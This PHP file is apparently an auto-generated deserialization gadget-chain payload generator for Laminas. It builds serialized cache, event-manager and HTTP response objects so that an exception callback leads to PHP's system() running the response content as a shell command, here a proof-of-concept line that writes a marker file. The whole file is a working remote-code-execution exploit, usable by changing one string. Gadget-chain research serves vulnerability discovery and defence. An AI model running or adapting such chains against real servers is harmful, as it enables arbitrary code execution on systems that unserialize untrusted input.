<?php
/**
 * PHP deserialization-chain payload generator
 * project: laminas  chain: rce-exc
 * chain: internalSetItem` throws -> `setItems.exception` listener `[Plugin\ExceptionHandler,'onException']` -> `call_user_func($exceptionCallback,$throwable)` with callback `[Response,'sendHeaders'] → call_user_func` (ExceptionHandler.php:59) then Response.php:101 → exh/tests/rce-exc.sh
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_rce-exc.php > payload.ser
 */

namespace Laminas\Cache\Psr\CacheItemPool {
#[\AllowDynamicProperties]
class CacheItemPoolDecorator {
    public $deferred;
    public $clock;
    public $storage;
    public $maximumKeyLength;
}

#[\AllowDynamicProperties]
class CacheItem {
    public $expiration;
    public $clock;
    public $key;
    public $value;
    public $isHit;
}
}

namespace Laminas\Cache\Psr {
#[\AllowDynamicProperties]
class Clock {
    public $timeZone;
}
}

namespace Laminas\Cache\Storage\Adapter {
#[\AllowDynamicProperties]
class Filesystem {
    public $events;
    public $eventHandles;
    public $pluginRegistry;
    public $capabilities;
    public $options;
    public $totalSpace;
    public $lastFileSpecId;
    public $lastFileSpec;
    public $filesystem;
    public $clock;
}

#[\AllowDynamicProperties]
class FilesystemOptions {
    public $__strictMode__;
    public $__prioritizedProperties__;
    public $adapter;
    public $keyPattern;
    public $namespace;
    public $readable;
    public $ttl;
    public $writable;
    public $cacheDir;
    public $clearStatCache;
    public $dirLevel;
    public $dirPermission;
    public $fileLocking;
    public $filePermission;
    public $namespaceSeparator;
    public $noAtime;
    public $noCtime;
    public $umask;
    public $unserializableClasses;
}
}

namespace Laminas\EventManager {
#[\AllowDynamicProperties]
class EventManager {
    public $events;
    public $eventPrototype;
    public $identifiers;
    public $sharedManager;
}

#[\AllowDynamicProperties]
class Event {
    public $name;
    public $target;
    public $params;
    public $stopPropagation;
}
}

namespace Laminas\Cache\Storage\Plugin {
#[\AllowDynamicProperties]
class ExceptionHandler {
    public $listeners;
    public $options;
}

#[\AllowDynamicProperties]
class PluginOptions {
    public $__strictMode__;
    public $clearingFactor;
    public $exceptionCallback;
    public $exitOnAbort;
    public $optimizingFactor;
    public $serializer;
    public $serializerOptions;
    public $throwExceptions;
}
}

namespace Laminas\Http\PhpEnvironment {
#[\AllowDynamicProperties]
class Response {
    public $metadata;
    public $content;
    public $version;
    public $headers;
    public $recommendedReasonPhrases;
    public $statusCode;
    public $reasonPhrase;
    public $headersSent;
    public $contentSent;
    public $headersSentHandler;
}
}

namespace Laminas\Cache\Storage {
#[\AllowDynamicProperties]
class Capabilities {
    public $maxKeyLength;
    public $ttlSupported;
    public $namespaceIsPrefix;
    public $supportedDataTypes;
    public $ttlPrecision;
    public $usesRequestTime;
}
}

namespace Laminas\Cache\Storage\Adapter\Filesystem {
#[\AllowDynamicProperties]
class LocalFilesystemInteraction {
}

#[\AllowDynamicProperties]
class Clock {
    public $timeZone;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
$BOOT = \getenv('HUNT_BOOT') ?: "/data/phpggc-hunt/projects/laminas/vendor/autoload.php";
// register PSR-4/classmap only (composer files not executed, avoiding framework eager classes conflicting with stubs)
$V = dirname($BOOT);
require $V . '/composer/ClassLoader.php';
$__l = new \Composer\Autoload\ClassLoader();
$__p4 = require $V . '/composer/autoload_psr4.php';
foreach ($__p4 as $__ns => $__paths) $__l->addPsr4($__ns, $__paths);
if (is_file($V . '/composer/autoload_classmap.php')) $__l->addClassMap(require $V . '/composer/autoload_classmap.php');
$__l->register();
\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        $n += 3; // DateTime/DateTimeImmutable fragment always has 3 property values (date/timezone_type/timezone)
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if ($cn !== 'DateTimeZone' && method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00deferred", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00storage", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItemPoolDecorator\x00maximumKeyLength"];
$v3 = (new \ReflectionClass('Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem'))->newInstanceWithoutConstructor();
$v3->__props = ["\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00expiration", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00clock", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00key", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00value", "\x00Laminas\\Cache\\Psr\\CacheItemPool\\CacheItem\x00isHit"];
setp($v3, "expiration", null);
$v5 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v6 = new \DateTimeZone("UTC");
setp($v5, "timeZone", $v6);
setp($v3, "clock", $v5);
setp($v3, "key", "nope/x");
setp($v3, "value", "x");
setp($v3, "isHit", true);
setp($v1, "deferred", ["k" => $v3]);
$v12 = (new \ReflectionClass('Laminas\\Cache\\Psr\\Clock'))->newInstanceWithoutConstructor();
$v12->__props = ["\x00Laminas\\Cache\\Psr\\Clock\x00timeZone"];
$v13 = new \DateTimeZone("UTC");
setp($v12, "timeZone", $v13);
setp($v1, "clock", $v12);
$v16 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem'))->newInstanceWithoutConstructor();
$v16->__props = ["\x00*\x00events", "\x00*\x00eventHandles", "\x00*\x00pluginRegistry", "\x00*\x00capabilities", "\x00*\x00options", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00totalSpace", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpecId", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00lastFileSpec", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00filesystem", "\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\x00clock"];
$v17 = (new \ReflectionClass('Laminas\\EventManager\\EventManager'))->newInstanceWithoutConstructor();
$v17->__props = ["\x00*\x00events", "\x00*\x00eventPrototype", "\x00*\x00identifiers", "\x00*\x00sharedManager"];
$v23 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Plugin\\ExceptionHandler'))->newInstanceWithoutConstructor();
$v23->__props = ["\x00*\x00listeners", "\x00*\x00options"];
setp($v23, "listeners", []);
$v25 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Plugin\\PluginOptions'))->newInstanceWithoutConstructor();
$v25->__props = ["\x00*\x00__strictMode__", "\x00*\x00clearingFactor", "\x00*\x00exceptionCallback", "\x00*\x00exitOnAbort", "\x00*\x00optimizingFactor", "\x00*\x00serializer", "\x00*\x00serializerOptions", "\x00*\x00throwExceptions"];
setp($v25, "__strictMode__", true);
setp($v25, "clearingFactor", 0);
$v29 = (new \ReflectionClass('Laminas\\Http\\PhpEnvironment\\Response'))->newInstanceWithoutConstructor();
$v29->__props = ["\x00*\x00metadata", "\x00*\x00content", "\x00*\x00version", "\x00*\x00headers", "\x00*\x00recommendedReasonPhrases", "\x00*\x00statusCode", "\x00*\x00reasonPhrase", "headersSent", "\x00*\x00contentSent", "\x00Laminas\\Http\\PhpEnvironment\\Response\x00headersSentHandler"];
setp($v29, "metadata", []);
setp($v29, "content", "\x0Aprintf RCE_EXC_OK > '/data/phpggc-hunt/projects/laminas/exh/proof/rce-exc-marker.txt'\x0A");
setp($v29, "version", null);
setp($v29, "headers", null);
setp($v29, "recommendedReasonPhrases", [100 => "Continue", 101 => "Switching Protocols", 102 => "Processing", 200 => "OK", 201 => "Created", 202 => "Accepted", 203 => "Non-Authoritative Information", 204 => "No Content", 205 => "Reset Content", 206 => "Partial Content", 207 => "Multi-status", 208 => "Already Reported", 226 => "IM Used", 300 => "Multiple Choices", 301 => "Moved Permanently", 302 => "Found", 303 => "See Other", 304 => "Not Modified", 305 => "Use Proxy", 306 => "Switch Proxy", 307 => "Temporary Redirect", 308 => "Permanent Redirect", 400 => "Bad Request", 401 => "Unauthorized", 402 => "Payment Required", 403 => "Forbidden", 404 => "Not Found", 405 => "Method Not Allowed", 406 => "Not Acceptable", 407 => "Proxy Authentication Required", 408 => "Request Time-out", 409 => "Conflict", 410 => "Gone", 411 => "Length Required", 412 => "Precondition Failed", 413 => "Content Too Large", 414 => "URI Too Long", 415 => "Unsupported Media Type", 416 => "Range Not Satisfiable", 417 => "Expectation Failed", 418 => "I'm a teapot", 422 => "Unprocessable Content", 423 => "Locked", 424 => "Failed Dependency", 425 => "Too Early", 426 => "Upgrade Required", 428 => "Precondition Required", 429 => "Too Many Requests", 431 => "Request Header Fields Too Large", 444 => "Connection Closed Without Response", 451 => "Unavailable For Legal Reasons", 499 => "Client Closed Request", 500 => "Internal Server Error", 501 => "Not Implemented", 502 => "Bad Gateway", 503 => "Service Unavailable", 504 => "Gateway Timeout", 505 => "HTTP Version not supported", 506 => "Variant Also Negotiates", 507 => "Insufficient Storage", 508 => "Loop Detected", 510 => "Not Extended", 511 => "Network Authentication Required", 599 => "Network Connect Timeout Error"]);
setp($v29, "statusCode", 200);
setp($v29, "reasonPhrase", null);
setp($v29, "headersSent", null);
setp($v29, "contentSent", false);
setp($v29, "headersSentHandler", "system");
setp($v25, "exceptionCallback", [0 => $v29, 1 => "sendHeaders"]);
setp($v25, "exitOnAbort", true);
setp($v25, "optimizingFactor", 0);
setp($v25, "serializer", "Laminas\\Serializer\\Adapter\\PhpSerialize");
setp($v25, "serializerOptions", []);
setp($v25, "throwExceptions", false);
setp($v23, "options", $v25);
setp($v17, "events", ["setItems.exception" => [1 => [0 => [0 => [0 => $v23, 1 => "onException"]]]]]);
$v111 = (new \ReflectionClass('Laminas\\EventManager\\Event'))->newInstanceWithoutConstructor();
$v111->__props = ["\x00*\x00name", "\x00*\x00target", "\x00*\x00params", "\x00*\x00stopPropagation"];
setp($v111, "name", null);
setp($v111, "target", null);
setp($v111, "params", []);
setp($v111, "stopPropagation", false);
setp($v17, "eventPrototype", $v111);
setp($v17, "identifiers", [0 => "Laminas\\Cache\\Storage\\Adapter\\AbstractAdapter", 1 => "Laminas\\Cache\\Storage\\Adapter\\Filesystem"]);
setp($v17, "sharedManager", null);
setp($v16, "events", $v17);
setp($v16, "eventHandles", []);
setp($v16, "pluginRegistry", null);
$v122 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Capabilities'))->newInstanceWithoutConstructor();
$v122->__props = ["maxKeyLength", "ttlSupported", "namespaceIsPrefix", "supportedDataTypes", "ttlPrecision", "usesRequestTime"];
setp($v122, "maxKeyLength", 249);
setp($v122, "ttlSupported", true);
setp($v122, "namespaceIsPrefix", true);
setp($v122, "supportedDataTypes", ["NULL" => true, "boolean" => true, "integer" => true, "double" => true, "string" => true, "array" => true, "object" => "object", "resource" => false]);
setp($v122, "ttlPrecision", 1);
setp($v122, "usesRequestTime", false);
setp($v16, "capabilities", $v122);
$v137 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\FilesystemOptions'))->newInstanceWithoutConstructor();
$v137->__props = ["\x00*\x00__strictMode__", "\x00*\x00__prioritizedProperties__", "\x00*\x00adapter", "\x00*\x00keyPattern", "\x00*\x00namespace", "\x00*\x00readable", "\x00*\x00ttl", "\x00*\x00writable", "\x00*\x00cacheDir", "\x00*\x00clearStatCache", "\x00*\x00dirLevel", "\x00*\x00dirPermission", "\x00*\x00fileLocking", "\x00*\x00filePermission", "\x00*\x00namespaceSeparator", "\x00*\x00noAtime", "\x00*\x00noCtime", "\x00*\x00umask", "\x00*\x00unserializableClasses"];
setp($v137, "__strictMode__", true);
setp($v137, "__prioritizedProperties__", []);
setp($v137, "adapter", $v16);
setp($v137, "keyPattern", "");
setp($v137, "namespace", "");
setp($v137, "readable", true);
setp($v137, "ttl", 0);
setp($v137, "writable", true);
setp($v137, "cacheDir", "/data/phpggc-hunt/projects/laminas/exh/proof");
setp($v137, "clearStatCache", false);
setp($v137, "dirLevel", 0);
setp($v137, "dirPermission", false);
setp($v137, "fileLocking", true);
setp($v137, "filePermission", false);
setp($v137, "namespaceSeparator", "");
setp($v137, "noAtime", true);
setp($v137, "noCtime", true);
setp($v137, "umask", false);
setp($v137, "unserializableClasses", true);
setp($v16, "options", $v137);
setp($v16, "totalSpace", null);
setp($v16, "lastFileSpecId", "");
setp($v16, "lastFileSpec", "");
$v160 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\LocalFilesystemInteraction'))->newInstanceWithoutConstructor();
$v160->__props = [];
setp($v16, "filesystem", $v160);
$v161 = (new \ReflectionClass('Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock'))->newInstanceWithoutConstructor();
$v161->__props = ["\x00Laminas\\Cache\\Storage\\Adapter\\Filesystem\\Clock\x00timeZone"];
$v162 = new \DateTimeZone("UTC");
setp($v161, "timeZone", $v162);
setp($v16, "clock", $v161);
setp($v1, "storage", $v16);
setp($v1, "maximumKeyLength", 249);

echo hunt_ws($v1);
}
